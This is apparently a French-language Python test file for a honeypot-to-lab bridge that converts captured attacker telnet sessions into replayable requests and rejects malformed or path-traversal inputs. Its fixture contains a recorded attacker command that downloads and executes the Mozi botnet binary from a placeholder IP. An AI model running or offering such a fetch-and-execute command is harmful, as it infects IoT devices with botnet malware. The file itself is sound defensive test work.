# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""Lot B (vivarium → DeviceLab) — pont pur-Python : demande DeviceLab LOT 1 {acteur, modele, session} et session
sas-telnet reconstruite depuis rapport["rejeu"] (sas_banc/pont_devicelab.py)."""
from sas_banc import devices, pont_devicelab, rejeu

PASSAGE = "20261211120000-0123abcd"
REJEU = {"session": "20261211T110844Z-b5d620e25890", "decor": "arm6",
         "chaine": ["20261211T110844Z-b5d620e25890", "20261211T115258Z-333f32b18f7f"], "debuts": [2],
         "commandes": ["enable", "sh", "cd /tmp;wget http://203.0.113.5:8088/Mozi.m;./Mozi.m"]}


def _rapport(exploit_id=None, charge=True, rejeu_=True, **extra):
    r = {"id": PASSAGE,
         "secondes_charges": [{"nom": "Mozi.m", "statut": "tiree", "port": 80, "sha256": "a" * 64, "taille": 42}]
         if charge else []}
    if rejeu_:
        r["rejeu"] = dict(REJEU)
    if exploit_id is not None:
        r["analyse"] = {"format": "secubox-sas-banc/analyse/1",
                        "exploits": [{"id": exploit_id, "nature": "exploit", "flux": 3}]}
    r.update(extra)
    return r


def test_demande_lot1_defaut_sans_famille():
    d = pont_devicelab.demande_pour(_rapport(), modeles_presents=["iot-telnet-busybox"], table=devices.charger(),
                                    session=PASSAGE)
    assert d == {"acteur": "vivarium", "modele": "iot-telnet-busybox", "session": PASSAGE}


def test_demande_fidele_si_modele_present():
    d = pont_devicelab.demande_pour(_rapport(exploit_id="upnp-soap-wanipconn"),
                                    modeles_presents=["routeur-upnp-realtek", "iot-telnet-busybox"],
                                    table=devices.charger(), session=PASSAGE)
    assert d["modele"] == "routeur-upnp-realtek"


def test_pas_de_charge_ou_pas_de_rejeu_rend_none():
    t = devices.charger()
    assert pont_devicelab.demande_pour(_rapport(charge=False), table=t, session=PASSAGE) is None
    assert pont_devicelab.demande_pour(_rapport(rejeu_=False), table=t, session=PASSAGE) is None
    assert pont_devicelab.demande_pour(_rapport(id="pas-un-ident"), table=t, session=PASSAGE) is None


def test_session_rejouable_lisible_par_lire_bruts():
    lignes = pont_devicelab.session_rejouable(_rapport())
    brut = "".join(__import__("json").dumps(x) + "\n" for x in lignes).encode()
    info = rejeu.lire_bruts(brut)
    assert [c["commande"] for c in info["commandes"]] == REJEU["commandes"]
    assert info["chaine"] == REJEU["chaine"] and info["decor"] == "arm6"
    assert "session" not in info["commandes"][0] and info["commandes"][2]["session"] == 2


def test_session_rejouable_refuse_les_formes_douteuses():
    assert pont_devicelab.session_rejouable({}) is None
    assert pont_devicelab.session_rejouable({"rejeu": {"session": "../x", "commandes": ["sh"]}}) is None
    assert pont_devicelab.session_rejouable({"rejeu": {"session": "s1", "commandes": ["", 3]}}) is None
    # décor hors motif ignoré ; débuts hors bornes ou booléens ignorés ; chaîne absente → la session seule
    lg = pont_devicelab.session_rejouable({"rejeu": {"session": "s1", "decor": "../x", "debuts": [True, 0, 99],
                                                    "commandes": ["a", "b"]}})
    assert [x["type"] for x in lg] == ["debut", "commande", "commande", "fin"] and "decor" not in lg[0]
